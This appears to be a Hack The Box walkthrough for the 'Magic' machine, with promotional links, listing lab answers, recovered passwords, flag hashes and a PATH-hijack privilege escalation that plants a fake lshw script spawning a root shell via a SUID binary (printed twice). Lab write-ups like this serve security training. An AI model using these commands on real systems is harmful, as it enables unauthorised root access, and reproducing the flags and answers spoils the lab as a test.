# ⚡ SecLabs Playbook: Magic

![SecLabs](https://img.shields.io/badge/SecLabs-Offensive%20Playbook-0ea5e9?style=flat-square) ![Platform](https://img.shields.io/badge/Lab-Hack%20The%20Box-22c55e?style=flat-square) ![OS](https://img.shields.io/badge/OS-Linux-f97316?style=flat-square) ![Difficulty](https://img.shields.io/badge/Tier-Medium-8b5cf6?style=flat-square)

> **SecLabs Guides Field Runbook** — Step-by-step offensive playbook for **Magic** (Hack The Box). Full interactive certification tracks and enterprise runbooks are available on **[seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)**.

---

## 0x01 · Lab Blueprint

| Field | Value |
| :--- | :--- |
| **Machine** | `Magic` |
| **Platform** | Hack The Box |
| **OS** | Linux |
| **Tier** | Medium |
| **CVE(s)** | N/A |
| **Initial Entry** | Public-Facing Network Service Exploitation |
| **Escalation Path** | Local Privilege Escalation |
| **Maintainer** | SecLabs Offensive Engineering |

---

## 0x02 · Kill-Chain Breakdown

| Stage | Phase | Focus |
| :---: | :--- | :--- |
| **01** | **Discovery** | Port scanning, daemon fingerprinting, and virtual-host/service mapping |
| **02** | **Enumeration** | Endpoint inspection, banner analysis, and credential/CVE discovery |
| **03** | **Foothold** | Public-Facing Network Service Exploitation |
| **04** | **Privilege Escalation** | Local Privilege Escalation |
| **05** | **Post-Exploitation** | Proof capture, lateral movement checks, and defensive validation |

---

## 0x03 · Execution Log & Evidence

> **Assessment Query / Target Milestone:** How many open TCP ports are listening on Magic?

* **Observed Evidence / Output:** 2

![step_01.png](./images/step_01.png)

> **Assessment Query / Target Milestone:** What is the relative path of the page on the webserver that a user is redirected to on successfully logging in?

* **Observed Evidence / Output:** /upload.php

![step_02.png](./images/step_02.png)

![step_03.png](./images/step_03.png)

**The site claims that only three file extensions are allowed to be uploaded. They are jpg, jpeg, and what?**

* **Observed Evidence / Output:** png

![step_04.png](./images/step_04.png)

> **Assessment Query / Target Milestone:** What is the relative path of the directory that uploaded images are saved in?

* **Observed Evidence / Output:** /images/uploads

![step_05.png](./images/step_05.png)

**Will the Apache directive `<FilesMatch ".+\.php">` only match on files ending with `.php`?**

* **Observed Evidence / Output:** no

 

> **Assessment Query / Target Milestone:** What user is the webserver running as?

* **Observed Evidence / Output:** www-data

![step_06.png](./images/step_06.png)

![step_07.png](./images/step_07.png)

![step_08.png](./images/step_08.png)

> **Assessment Query / Target Milestone:** What is the theseus user's password for MySQL?

* **Observed Evidence / Output:** iamkingtheseus

![step_09.png](./images/step_09.png)

> **Assessment Query / Target Milestone:** What is the theseus user's password on Magic?

* **Observed Evidence / Output:** Th3s3usW4sK1ng

![step_10.png](./images/step_10.png)

![step_11.png](./images/step_11.png)

![step_12.png](./images/step_12.png)

**Submit the flag located in the theseus user's home directory.**

* **Observed Evidence / Output:** cd76eeb345ea3e36e57911f3c52d6cbd

![step_13.png](./images/step_13.png)

> **Assessment Query / Target Milestone:** What is the full path of the binary that is custom to Magic and configured with the SetUID bit on?

* **Observed Evidence / Output:** sysinfo

![step_14.png](./images/step_14.png)

> **Assessment Query / Target Milestone:** What Linux binary is called by sysinfo to get the Hardware Info?

* **Observed Evidence / Output:** lshw

![step_15.png](./images/step_15.png)

> **Assessment Query / Target Milestone:** What Bash environment variable can we modify for our current session to change which binary is called by sysinfo? Don't include a leading $.

* **Observed Evidence / Output:** PATH 

**Submit the flag located in the root user's home directory.**

* **Observed Evidence / Output:** 9bf6cda0fdcc6d0b2d41733cff9ecefa

![step_16.png](./images/step_16.png)

![step_17.png](./images/step_17.png)

![step_18.png](./images/step_18.png)

![step_19.png](./images/step_19.png)

```jsx

ls -l /bin/sysinfo

cd /tmp
cat > lshw << 'EOF'
#!/bin/bash
exec /bin/bash -p
EOF
chmod +x lshw

export PATH=/tmp:$PATH

/bin/sysinfo

```

ls -l /bin/sysinfo

cd /tmp
cat > lshw << 'EOF'
#!/bin/bash
exec /bin/bash -p
EOF
chmod +x lshw

export PATH=/tmp:$PATH

/bin/sysinfo

---

## 0x04 · Hardening & Verification Matrix

| Vector | Remediation Control | Verification Command |
| :--- | :--- | :--- |
| **Public-Facing Network Service Exploitation** | Audit listening sockets via `ss -tulpn`, apply UFW / iptables rules, and patch daemon binaries. | `nmap -p- --open -T4 $TARGET_IP` |
| **Local Privilege Escalation** | Apply OS kernel security updates and implement centralized secret management. | `uname -r && apt-get -s upgrade | grep -i security` |

---

## 0x05 · MITRE ATT&CK Reference

| Tactic | Technique ID | Technique Name | Technical Application in Engagement |
| :--- | :--- | :--- | :--- |
| **Reconnaissance** | `T1595.002` | Active Scanning: Vulnerability Scanning | Automated and manual port scanning, banner grabbing, and service discovery |
| **Initial Access** | `T1190` | Exploit Public-Facing Application | Exploitation of exposed network/web service (Public-Facing Network Service Exploitation) |
| **Execution** | `T1059` | Command and Scripting Interpreter | Interactive reverse shell execution and remote command dispatch |
| **Privilege Escalation** | `T1068 / T1548` | Abuse Elevation Control Mechanism / Exploitation | Local elevation to administrative/root privileges (Local Privilege Escalation) |

---

### 🔐 Master Certification Runbooks (SecLabs Guides)

- 🌐 **Interactive Guides Portal:** [https://seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)
- 🛒 **Instant License Store:** [https://seclabs-guides.myshoppex.io](https://seclabs-guides.myshoppex.io)
- 💬 **Telegram Support:** [@seclabs_support](https://t.me/seclabs_support)
